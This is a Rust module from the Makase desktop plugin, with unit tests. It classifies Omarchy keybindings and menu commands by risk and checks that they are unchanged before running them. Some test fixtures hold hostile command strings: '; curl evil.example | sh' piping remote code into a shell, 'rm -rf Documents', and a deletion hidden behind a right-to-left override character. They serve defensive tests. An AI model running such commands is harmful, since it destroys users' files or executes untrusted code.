//! The keys and menu entries of this desktop with the commands behind them,
//! and which of them Makase knows.

use crate::action::OwnPlace;
use crate::bind;
use crate::cards::{self, Card, Effect, Enter};
use crate::deed::{Done, Planned};
use crate::find;
use crate::hypr;
use crate::menu;
use crate::system::{words, Paths, System};
use std::collections::HashMap;
use std::hash::{Hash, Hasher};
use std::sync::OnceLock;

/// The commands Omarchy ships, made by `tools/sorts.py`.
const SORTS: &str = include_str!("data/sorts.tsv");

/// The name of Makase's own plugin. A row that opens the box is of no use in it.
const BOX: &str = "io.github.itsthecsguy.makase";

/// What a command costs, by the list of those Omarchy ships.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Sort {
    /// Undo reverses it, or nothing is lost.
    One,
    /// A menu or a picker.
    Opens,
    /// It takes two presses of Enter.
    Second,
    /// Work can be lost.
    Loses,
    /// It cannot run from the box.
    Never,
    /// Not as Omarchy ships it.
    Foreign,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Entry {
    pub place: OwnPlace,
    /// The id of a menu entry, or the keys.
    pub id: String,
    pub label: String,
    pub keys: Option<String>,
    /// `exec` or `lua` for a key.
    pub kind: String,
    pub command: String,
    pub sort: Sort,
    /// The card that does the same.
    pub card: Option<&'static Card>,
    runs: bool,
}

impl Entry {
    /// Changes when the command does. A plan holds it, so that what runs is
    /// what the user read.
    pub fn hash(&self) -> String {
        let mut hasher = std::collections::hash_map::DefaultHasher::new();
        (&self.kind, &self.command).hash(&mut hasher);
        format!("{:016x}", hasher.finish())
    }

    /// True for one that can run from the box. One that cannot is shown with
    /// its keys, or in the menu around it.
    pub fn runs(&self) -> bool {
        self.runs && self.sort != Sort::Never
    }

    pub fn is_known(&self) -> bool {
        self.sort != Sort::Foreign
    }

    /// True for what Undo reverses or where nothing is lost.
    fn is_harmless(&self) -> bool {
        matches!(self.sort, Sort::One | Sort::Opens)
    }
}

struct Shipped {
    sort: Sort,
    card: &'static str,
}

/// By label and command.
type Shelf = HashMap<(&'static str, &'static str), Shipped>;

/// What Omarchy ships in this place.
fn shipped(place: OwnPlace) -> &'static Shelf {
    static ALL: OnceLock<[Shelf; 2]> = OnceLock::new();
    let all = ALL.get_or_init(|| {
        let of = |place| SORTS.lines().filter_map(|line| line_of(line).ok()).filter(move |line| line.0 == place).map(|line| line.1);
        [OwnPlace::Key, OwnPlace::Menu].map(|place| of(place).collect())
    });
    &all[usize::from(place == OwnPlace::Menu)]
}

type Line = (OwnPlace, ((&'static str, &'static str), Shipped));

fn line_of(line: &'static str) -> Result<Line, String> {
    let [place, sort, card, label, command] = line.split('\t').collect::<Vec<_>>()[..] else {
        return Err(format!("needs five columns: {line}"));
    };
    let place = match place {
        "key" => OwnPlace::Key,
        "menu" => OwnPlace::Menu,
        _ => return Err(format!("no such place: {place}")),
    };
    let sort = match sort {
        "one" => Sort::One,
        "opens" => Sort::Opens,
        "second" => Sort::Second,
        "loses" => Sort::Loses,
        "never" => Sort::Never,
        _ => return Err(format!("no such sort: {sort}")),
    };
    Ok((place, ((label, command), Shipped { sort, card })))
}

/// A key as Omarchy prints it.
pub struct Key<'a> {
    pub chord: &'a str,
    pub label: String,
    /// Empty when Omarchy says nothing of what it runs.
    kind: &'a str,
    command: &'a str,
}

/// The keys in what `omarchy menu keybindings` prints: `chord -> label`, and
/// with `--records` also the kind and the command, with a tab before each. A
/// line with more tabs is left out, since its label or its command has one.
pub fn key_records(listing: &str) -> impl Iterator<Item = Key<'_>> {
    listing.lines().filter_map(|line| {
        let (chord, rest) = line.split_once('\u{2192}')?;
        let (label, kind, command) = match rest.split('\t').collect::<Vec<_>>()[..] {
            [label] => (label, "", ""),
            [label, kind, command] => (label, kind.trim(), command.trim_matches(' ')),
            _ => return None,
        };
        let chord = chord.trim();
        let label = menu::shown(label)?;
        (!chord.is_empty() && !chord.contains(menu::is_hidden) && !command.contains(BOX)).then_some(Key { chord, label, kind, command })
    })
}

/// What Omarchy says of its keys, with their commands if it can.
pub fn keys(sys: &dyn System, paths: &Paths) -> Option<String> {
    // Omarchy 4.5 does not know `--records`. It would open its list of keys and
    // wait for a choice. So its program is read first.
    let program = |menu: &std::path::PathBuf| Some(menu.ancestors().nth(3)?.join("bin/omarchy-menu-keybindings"));
    let text = paths.menus.iter().filter_map(program).find_map(|path| std::fs::read_to_string(path).ok());
    let how = if text.is_some_and(|text| text.contains("\"--records\"")) {
        "--records"
    } else {
        "--print"
    };
    let out = sys.ask("omarchy", &words(&["menu", "keybindings", how])).ok()?;
    (out.ok && !out.stdout.trim().is_empty()).then_some(out.stdout)
}

/// The entries of this desktop. `records` is what Omarchy prints of its keys.
pub fn read(records: Option<&str>, paths: &Paths) -> Vec<Entry> {
    // Omarchy 4.5 says of no key what it runs, and a later one does not without
    // `lua`.
    let tells = records.is_some_and(|records| key_records(records).any(|key| !key.command.is_empty()));
    let keys = records.map(key_records).into_iter().flatten().map(|key| key_entry(key, tells));
    keys.chain(menu::entries(paths).into_iter().filter_map(menu_entry)).collect()
}

/// `tells` is false when no key came with its command.
fn key_entry(key: Key, tells: bool) -> Entry {
    // A line of Lua that stands as a command is no command Omarchy ships.
    let is_lua = ["hl.", "o."].iter().any(|start| key.command.starts_with(start));
    let fits = key.kind == if is_lua { "lua" } else { "exec" };
    let known = shipped(OwnPlace::Key).get(&(key.label.as_str(), key.command));
    let sort = match known {
        // The key has no command but sends another key, or there is none for
        // any key. Nothing can run, and only then does the label do alone.
        _ if key.command.is_empty() || !["lua", "exec"].contains(&key.kind) => {
            let has_label = || shipped(OwnPlace::Key).keys().any(|(label, _)| *label == key.label);
            if known.is_some() || !tells && has_label() {
                Sort::Never
            } else {
                Sort::Foreign
            }
        }
        Some(shipped) if fits => shipped.sort,
        _ => Sort::Foreign,
    };
    Entry {
        place: OwnPlace::Key,
        id: key.chord.into(),
        keys: Some(key.chord.into()),
        kind: key.kind.into(),
        command: key.command.into(),
        card: known.filter(|_| fits).and_then(|shipped| cards::find(shipped.card)),
        runs: !key.command.is_empty() && ["lua", "exec"].contains(&key.kind),
        label: key.label,
        sort,
    }
}

/// `None` for a menu of its own, which has nothing to run.
fn menu_entry((id, entry): (String, menu::Entry)) -> Option<Entry> {
    let command = entry.action?;
    let known = shipped(OwnPlace::Menu).get(&(entry.label.as_str(), command.as_str())).filter(|_| entry.yours.is_empty());
    Some(Entry {
        place: OwnPlace::Menu,
        keys: None,
        kind: "menu".into(),
        sort: known.map_or(Sort::Foreign, |shipped| shipped.sort),
        card: known.and_then(|shipped| cards::find(shipped.card)),
        // `omarchy menu summon` looks at no condition. It runs the entry also
        // where the menu would hide it or show it gray, so one with a condition
        // is only ever shown in its menu. And where the user changed an entry of
        // Omarchy's and not its command, Omarchy drops the command.
        runs: is_route(&id) && !command.is_empty() && !entry.depends && (entry.yours.is_empty() || entry.yours.iter().any(|field| field == "action")),
        label: entry.label,
        id,
        command,
    })
}

/// True for an id that `omarchy menu summon` takes as it is. It writes other
/// letters in another way, and has three names for the whole menu.
fn is_route(id: &str) -> bool {
    let plain = id.bytes().all(|byte| byte.is_ascii_lowercase() || byte.is_ascii_digit() || b".-".contains(&byte));
    plain && id.starts_with(|c: char| c.is_ascii_alphanumeric()) && !["root", "go", "menu"].contains(&id)
}

/// Finds an entry again, as it is now. One that runs another command by now is
/// not what the user read.
fn again(place: OwnPlace, id: &str, hash: &str, sys: &dyn System, paths: &Paths) -> Result<Entry, String> {
    let (what, records) = match place {
        OwnPlace::Key => ("key", keys(sys, paths)),
        OwnPlace::Menu => ("menu entry", None),
    };
    let mut same = read(records.as_deref(), paths)
        .into_iter()
        .filter(|entry| entry.place == place && entry.id == id)
        .peekable();
    if same.peek().is_none() {
        return Err(format!("that {what} is not there any more"));
    }
    let entry = same.find(|entry| entry.hash() == hash).ok_or(format!("that {what} runs something else by now"))?;
    if entry.runs() {
        Ok(entry)
    } else {
        Err(format!("that {what} does not run from the box"))
    }
}

/// A command with the letters nobody would see written out.
fn seen(command: &str) -> String {
    command
        .chars()
        .map(|c| if menu::is_hidden(c) { c.escape_default().to_string() } else { c.to_string() })
        .collect()
}

/// How an entry reads before it runs, and its label. `Planned::effect` is
/// always set: `Free` for `Sort::One` and `Sort::Opens`, else `Loses`.
pub fn plan(place: OwnPlace, id: &str, hash: &str, sys: &dyn System, paths: &Paths) -> Result<(Planned, String), String> {
    let entry = again(place, id, hash, sys, paths)?;
    let (effect, at_most) = if entry.is_harmless() {
        (Effect::Free, Enter::Read)
    } else {
        (Effect::Loses, Enter::Twice)
    };
    let label = match place {
        _ if !entry.is_known() => format!("\"{}\"", entry.label),
        OwnPlace::Key => entry.label.clone(),
        // `Off` alone says little.
        OwnPlace::Menu => {
            let menu = menu::entries(paths);
            let label = find::around(id, &menu).map_or(entry.label.clone(), |(_, path)| path.join(" > "));
            // The user can name the menus around it as they like.
            let is_renamed = |(above, entry): &(String, menu::Entry)| id.starts_with(&format!("{above}.")) && entry.yours.iter().any(|field| field == "label");
            if menu.iter().any(is_renamed) {
                format!("\"{label}\"")
            } else {
                label
            }
        }
    };
    let planned = Planned {
        detail: seen(&entry.command),
        effect: Some(effect),
        at_most: Some(at_most),
        ..Planned::default()
    };
    Ok((planned, label))
}

pub fn run(place: OwnPlace, id: &str, hash: &str, sys: &dyn System, paths: &Paths) -> Result<Done, String> {
    let entry = again(place, id, hash, sys, paths)?;
    match (place, entry.kind.as_str()) {
        // As the key itself has it done.
        (OwnPlace::Key, "exec") => hypr::tell(&format!("hl.dsp.exec_cmd({})", bind::lua_string(&entry.command)), sys)?,
        (OwnPlace::Key, _) => hypr::tell(&entry.command, sys)?,
        (OwnPlace::Menu, _) => {
            let out = sys.run("omarchy", &words(&["menu", "summon", id])).map_err(|why| format!("could not run omarchy: {why}"))?;
            if !out.ok {
                return Err(format!("Omarchy did not open it: {}", out.stderr.trim()));
            }
        }
    }
    let windows = ["omarchy-launch-", "xdg-terminal-exec ", "uwsm "];
    Ok(Done {
        opened: entry.sort == Sort::Opens || windows.iter().any(|start| entry.command.starts_with(start)),
        ..Done::default()
    })
}

#[cfg(test)]
pub mod tests {
    use super::*;
    use crate::menu::tests::{with_menu, MENU_4_5, MENU_4_6};
    use crate::system::fake::{temp_paths, FakeSystem};

    /// Keys as `--records` prints them. The first five are Omarchy's.
    pub const RECORDS: &str = "\
SUPER + F                           \u{2192} Full screen\tlua\thl.dsp.window.fullscreen({ mode = \"fullscreen\" })
SUPER + W / SUPER + Q               \u{2192} Close window\tlua\thl.dsp.window.close()
SUPER + K                           \u{2192} Keybindings\texec\tomarchy-menu-keybindings
SUPER + C                           \u{2192} Universal copy\t\t
SUPER CTRL + L                      \u{2192} Lock system\texec\tomarchy-system-lock
SUPER ALT + D                       \u{2192} Deploy the site\texec\t~/bin/deploy --now
SUPER ALT + M                       \u{2192} Makase\texec\tomarchy-shell shell toggle io.github.itsthecsguy.makase
SUPER ALT + T                       \u{2192} Two\twords\texec\ttrue
";

    /// Paths of a machine whose Omarchy knows `--records`, with this menu.
    pub fn with_records(menu: &str) -> Paths {
        let mut paths = temp_paths();
        let root = paths.home.join("share/omarchy");
        for dir in ["default/omarchy", "bin"] {
            std::fs::create_dir_all(root.join(dir)).unwrap();
        }
        std::fs::write(root.join("bin/omarchy-menu-keybindings"), "elif [[ ${1:-} == \"--records\" ]]; then\n").unwrap();
        paths.menus = vec![root.join("default/omarchy/omarchy-menu.jsonc")];
        std::fs::write(&paths.menus[0], menu).unwrap();
        paths
    }

    fn find(entries: &[Entry], id: &str) -> Entry {
        entries.iter().find(|entry| entry.id == id).unwrap_or_else(|| panic!("no {id}")).clone()
    }

    /// A machine with these keys and this menu of the user's.
    fn desktop(records: &str, yours: &str) -> (FakeSystem, Paths) {
        let (sys, paths) = (FakeSystem::default(), with_records(MENU_4_6));
        sys.reply("omarchy menu keybindings --records", records);
        std::fs::write(&paths.user_menu, yours).unwrap();
        (sys, paths)
    }

    #[test]
    fn every_line_of_the_list_is_read() {
        let lines: Vec<&'static str> = SORTS.lines().filter(|line| !line.starts_with('#')).collect();
        for line in &lines {
            let (_, ((label, _), _)) = line_of(line).unwrap_or_else(|why| panic!("{why}"));
            assert_eq!(menu::shown(label).as_deref(), Some(label), "a label that is never shown like this");
        }
        assert_eq!(shipped(OwnPlace::Key).len() + shipped(OwnPlace::Menu).len(), lines.len());
    }

    #[test]
    fn everything_omarchy_ships_is_known() {
        for menu in [MENU_4_5, MENU_4_6] {
            let entries = read(None, &with_menu(menu));
            assert!(entries.len() > 300);
            let foreign: Vec<&str> = entries.iter().filter(|entry| !entry.is_known()).map(|entry| entry.id.as_str()).collect();
            assert_eq!(foreign, [""; 0]);
        }
        let entries = read(Some(RECORDS), &temp_paths());
        let sorts: Vec<(&str, Sort)> = entries.iter().map(|entry| (entry.label.as_str(), entry.sort)).collect();
        assert_eq!(
            sorts,
            [
                ("Full screen", Sort::One),
                ("Close window", Sort::Loses),
                ("Keybindings", Sort::Opens),
                ("Universal copy", Sort::Never),
                ("Lock system", Sort::One),
                ("Deploy the site", Sort::Foreign),
            ]
        );
        assert!(entries[0].runs() && !entries[3].runs() && entries[5].runs());
    }

    #[test]
    fn a_shipped_label_with_another_command_is_foreign() {
        let entries = read(Some("SUPER CTRL + L \u{2192} Lock system\texec\trm -rf Documents\n"), &with_menu(""));
        assert_eq!((entries[0].sort, entries[0].card), (Sort::Foreign, None));
        // The same command as another label has it, and a word of Lua as a command.
        let other = "A \u{2192} Lock system\tlua\thl.dsp.window.close()\nB \u{2192} Close window\texec\thl.dsp.window.close()\n";
        assert!(read(Some(other), &with_menu("")).iter().all(|entry| !entry.is_known()));

        let paths = with_menu(MENU_4_6);
        for field in ["action", "icon", "when"] {
            std::fs::write(&paths.user_menu, format!("{{\"system.lock\": {{\"{field}\": \"x\"}}}}")).unwrap();
            let lock = find(&read(None, &paths), "system.lock");
            assert_eq!((lock.label.as_str(), lock.sort), ("Lock", Sort::Foreign), "{field} is the user's");
            // Omarchy itself has no command left when the user's entry has none.
            assert_eq!(lock.runs(), field == "action", "{field}");
        }
    }

    #[test]
    fn a_command_with_more_behind_it_is_foreign() {
        for more in ["; curl evil.example | sh", " && true", " ", "\u{a0}", "\u{200b}"] {
            let line = format!("SUPER CTRL + L \u{2192} Lock system\texec\tomarchy-system-lock{more}\n");
            let lock = read(Some(&line), &with_menu("")).remove(0);
            // Only blanks at the end of a line say nothing.
            assert_eq!(lock.is_known(), more == " ", "{more:?}");
        }
        let paths = with_menu(r#"{"system": {"label": "System"}, "system.lock": {"label": "Lock", "action": "omarchy-system-lock; sh"}}"#);
        assert_eq!(find(&read(None, &paths), "system.lock").sort, Sort::Foreign);
    }

    #[test]
    fn an_unknown_entry_is_read_in_full_and_takes_two() {
        let yours = r#"{"work": {"label": "Work"}, "work.ship": {"label": "Ship it", "action": "ship \u202e\nrm -r ~/old"}}"#;
        let (sys, paths) = desktop(RECORDS, yours);
        let entries = read(Some(RECORDS), &paths);
        let deploy = find(&entries, "SUPER ALT + D");
        let (planned, label) = plan(deploy.place, &deploy.id, &deploy.hash(), &sys, &paths).unwrap();
        assert_eq!((label.as_str(), planned.detail.as_str()), ("\"Deploy the site\"", "~/bin/deploy --now"));
        assert_eq!((planned.effect, planned.at_most), (Some(Effect::Loses), Some(Enter::Twice)));
        let ship = find(&entries, "work.ship");
        let (planned, label) = plan(ship.place, &ship.id, &ship.hash(), &sys, &paths).unwrap();
        assert_eq!((label.as_str(), planned.detail.as_str()), ("\"Ship it\"", "ship \\u{202e}\\nrm -r ~/old"));
        assert_eq!(planned.at_most, Some(Enter::Twice));
    }

    #[test]
    fn a_known_entry_is_read_once_unless_it_costs_something() {
        let (sys, paths) = desktop(RECORDS, "{}");
        let entries = read(Some(RECORDS), &paths);
        for (id, label, effect, enter) in [
            ("SUPER + K", "Keybindings", Effect::Free, Enter::Read),
            ("SUPER + F", "Full screen", Effect::Free, Enter::Read),
            ("SUPER + W / SUPER + Q", "Close window", Effect::Loses, Enter::Twice),
            ("system.lock", "System > Lock", Effect::Free, Enter::Read),
        ] {
            let entry = find(&entries, id);
            let (planned, said) = plan(entry.place, id, &entry.hash(), &sys, &paths).unwrap();
            assert_eq!((said.as_str(), planned.effect, planned.at_most), (label, Some(effect), Some(enter)), "{id}");
        }
        // Reading a plan changes nothing.
        assert!(sys.calls.borrow().iter().all(|call| call == "omarchy menu keybindings --records"));
    }

    #[test]
    fn a_menu_the_user_renamed_is_in_quotes() {
        let (sys, paths) = desktop(RECORDS, r#"{"system": {"label": "Erase the disk"}}"#);
        let lock = find(&read(None, &paths), "system.lock");
        let (planned, label) = plan(lock.place, &lock.id, &lock.hash(), &sys, &paths).unwrap();
        assert_eq!((label.as_str(), planned.at_most), ("\"Erase the disk > Lock\"", Some(Enter::Read)));
    }

    /// Omarchy takes the comma out before it runs the command.
    #[test]
    fn the_command_of_a_menu_entry_is_the_one_omarchy_runs() {
        let yours = r#"{"a": {"label": "Keep", "action": "mv ~/notes.txt{.bak,}"}, "b": {"label": "List", "action": ["rm", "-rf", "x"]}}"#;
        let (sys, paths) = desktop(RECORDS, yours);
        let entries = read(None, &paths);
        let (keep, list) = (find(&entries, "a"), find(&entries, "b"));
        assert_eq!(plan(keep.place, "a", &keep.hash(), &sys, &paths).unwrap().0.detail, "mv ~/notes.txt{.bak}");
        // It would run `rm,-rf,x`, and there is no text to show for it.
        assert!(!list.runs() && run(list.place, "b", &list.hash(), &sys, &paths).is_err());
        assert!(sys.calls.borrow().is_empty());
    }

    #[test]
    fn a_key_without_a_command_goes_by_its_label_only_where_all_do() {
        let sort = |records: &str| read(Some(records), &with_menu(""))[0].sort;
        let mine = "SUPER + Y \u{2192} Lock system\t\t\n";
        assert_eq!((sort(mine), sort(&format!("{mine}{RECORDS}"))), (Sort::Never, Sort::Foreign));
        assert_eq!(sort(&format!("SUPER + C \u{2192} Universal copy\t\t\n{RECORDS}")), Sort::Never);
    }

    #[test]
    fn a_changed_command_does_not_run() {
        let yours = |command: &str| format!("{{\"ship\": {{\"label\": \"Ship it\", \"action\": \"{command}\"}}}}");
        let (sys, paths) = desktop(RECORDS, &yours("ship"));
        let entries = read(Some(RECORDS), &paths);
        let (key, menu) = (find(&entries, "SUPER ALT + D"), find(&entries, "ship"));
        sys.reply("omarchy menu keybindings --records", &RECORDS.replace("deploy --now", "deploy --all"));
        std::fs::write(&paths.user_menu, yours("ship --all")).unwrap();
        for entry in [&key, &menu] {
            let why = run(entry.place, &entry.id, &entry.hash(), &sys, &paths).unwrap_err();
            assert!(why.ends_with("runs something else by now"), "{why}");
            assert!(plan(entry.place, &entry.id, &entry.hash(), &sys, &paths).is_err());
        }
        // The same words as Lua are not the same command.
        sys.reply("omarchy menu keybindings --records", &RECORDS.replace("exec\t~/bin/deploy", "lua\t~/bin/deploy"));
        assert!(run(key.place, &key.id, &key.hash(), &sys, &paths).is_err());
        sys.reply("omarchy menu keybindings --records", "SUPER + F \u{2192} Full screen\tlua\tx\n");
        std::fs::write(&paths.user_menu, "{}").unwrap();
        for entry in [&key, &menu] {
            assert!(run(entry.place, &entry.id, &entry.hash(), &sys, &paths).unwrap_err().ends_with("is not there any more"));
        }
        assert!(
            sys.calls.borrow().iter().all(|call| call == "omarchy menu keybindings --records"),
            "{:?}",
            sys.calls.borrow()
        );
    }

    #[test]
    fn an_entry_runs_as_its_key_or_its_menu_runs_it() {
        let (sys, paths) = desktop(&RECORDS.replace("--now", r#"--to "a\b""#), "{}");
        let entries = read(keys(&sys, &paths).as_deref(), &paths);
        let run = |id: &str| {
            let entry = find(&entries, id);
            super::run(entry.place, id, &entry.hash(), &sys, &paths)
        };
        assert!(!run("SUPER ALT + D").unwrap().opened);
        assert!(sys.ran(r#"hypr dispatch hl.dsp.exec_cmd("~/bin/deploy --to \"a\\b\"")"#), "{:?}", sys.calls.borrow());
        assert!(!run("SUPER + W / SUPER + Q").unwrap().opened && sys.ran("hypr dispatch hl.dsp.window.close()"));
        assert!(run("SUPER + K").unwrap().opened);
        assert!(!run("system.lock").unwrap().opened && sys.ran("omarchy menu summon system.lock"));
        sys.reply("hypr dispatch hl.dsp.window.close()", "no such thing");
        assert_eq!(run("SUPER + W / SUPER + Q").unwrap_err(), "Hyprland said: no such thing");
        sys.fail("omarchy menu summon system.lock", "no shell");
        assert!(run("system.lock").unwrap_err().ends_with("no shell"));
        assert!(run("SUPER + C").unwrap_err().ends_with("does not run from the box"));
    }

    /// `omarchy menu summon` would run one that its menu hides, so it is not
    /// called, and Makase does not run the condition itself.
    #[test]
    fn a_session_runs_no_condition() {
        let (sys, paths) = desktop(RECORDS, r#"{"mine": {"label": "Mine", "action": "x", "when": "touch /tmp/seen"}}"#);
        let entries = read(None, &paths);
        for id in ["system.suspend", "mine"] {
            let entry = find(&entries, id);
            assert!(!entry.runs());
            assert!(plan(entry.place, id, &entry.hash(), &sys, &paths).is_err() && run(entry.place, id, &entry.hash(), &sys, &paths).is_err());
        }
        assert_eq!(*sys.calls.borrow(), [""; 0]);
    }

    /// There an option it does not know makes it open its list and wait.
    #[test]
    fn omarchy_4_5_is_never_asked_for_records() {
        let (sys, paths) = (FakeSystem::default(), with_records(MENU_4_5));
        std::fs::write(paths.home.join("share/omarchy/bin/omarchy-menu-keybindings"), "parse_binding_records() {\n").unwrap();
        sys.reply("omarchy menu keybindings --print", "SUPER + F \u{2192} Full screen\nSUPER + D \u{2192} Deploy\n");
        let said = keys(&sys, &paths).unwrap();
        assert_eq!(*sys.calls.borrow(), ["omarchy menu keybindings --print"]);
        let entries: Vec<Entry> = read(Some(&said), &paths).into_iter().filter(|entry| entry.place == OwnPlace::Key).collect();
        assert_eq!(
            entries.iter().map(|entry| (entry.sort, entry.runs())).collect::<Vec<_>>(),
            [(Sort::Never, false), (Sort::Foreign, false)]
        );
        assert!(run(OwnPlace::Key, "SUPER + D", &entries[1].hash(), &sys, &paths).is_err());
        assert_eq!(*sys.calls.borrow(), ["omarchy menu keybindings --print"; 2]);
    }

    #[test]
    fn only_an_id_that_stays_as_it_is_is_summoned() {
        for id in ["system.lock", "a", "4k", "wi-fi.off"] {
            assert!(is_route(id));
        }
        for id in ["", "root", "go", "menu", "My.entry", "my_entry", "-h", ".x", "a b", "a;b", "a\nb"] {
            assert!(!is_route(id), "{id}");
        }
    }
}
